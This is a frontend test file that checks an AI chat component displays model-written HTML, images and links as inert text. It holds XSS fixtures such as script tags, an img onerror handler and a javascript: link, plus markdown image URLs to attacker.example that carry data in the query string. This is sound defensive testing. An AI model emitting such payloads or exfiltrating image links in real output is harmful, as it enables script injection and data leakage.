import { render, screen } from '@testing-library/react'
import { expect, it } from 'vitest'
import { AssistantText } from './AssistantText'

it('shows HTML the model wrote as text and never runs it', () => {
  // WEB-01, SEC-06
  const text = 'Add **this** to <Directory /var/www>\n\n<script>alert(1)</script> <img src=x onerror="alert(1)">'
  const { container } = render(<AssistantText text={text} />)
  expect(container.querySelector('script, img')).toBeNull()
  expect(screen.getByText('this').tagName).toBe('STRONG')
  expect(container.textContent).toContain('<Directory /var/www>')
  expect(container.textContent).toContain('<script>alert(1)</script>')
})

it('shows images as text and never loads them', () => {
  // #133: loading an image sends a request to an address the model wrote.
  const text = [
    'Inline ![chart](https://attacker.example/c.png?d=web1) and [![badge](https://attacker.example/b.svg)](https://example.com)',
    '',
    'By reference ![logo][1]',
    '',
    '[1]: https://attacker.example/r.png?d=web1',
  ].join('\n')
  const { container } = render(<AssistantText text={text} />)
  expect(container.querySelector('img')).toBeNull()
  expect(container.textContent).toContain('![chart](https://attacker.example/c.png?d=web1)')
  expect(container.textContent).toContain('![badge](https://attacker.example/b.svg)')
  expect(container.textContent).toContain('![logo](https://attacker.example/r.png?d=web1)')
})

it('drops links to scripts', () => {
  render(<AssistantText text="[open](javascript:alert(1))" />)
  expect(screen.getByText('open').getAttribute('href') ?? '').not.toContain('javascript')
})

it('shows tables, and HTML inside them stays text', () => {
  const { container } = render(<AssistantText text={'| 서버 | 판정 |\n|---|---|\n| web1 | <b>취약</b> |'} />)
  expect(screen.getByRole('table')).toHaveTextContent('web1')
  expect(container.querySelector('b')).toBeNull()
  expect(screen.getByRole('table')).toHaveTextContent('<b>취약</b>')
})

it('shows an answer split into blocks as one, code and lists kept whole', () => {
  const text = [
    'First paragraph.',
    '',
    '```sh',
    'grep telnet /etc/services',
    '',
    'echo done',
    '```',
    '',
    '1. Collect',
    '',
    '   again later',
    '2. Judge',
  ].join('\n')
  const { container } = render(<AssistantText text={text} />)
  expect(container.querySelectorAll('pre')).toHaveLength(1)
  expect(container.querySelector('pre')).toHaveTextContent('grep telnet /etc/services echo done')
  expect(container.querySelectorAll('ol')).toHaveLength(1)
  expect(container.querySelector('ol')).toHaveTextContent('again later')
})
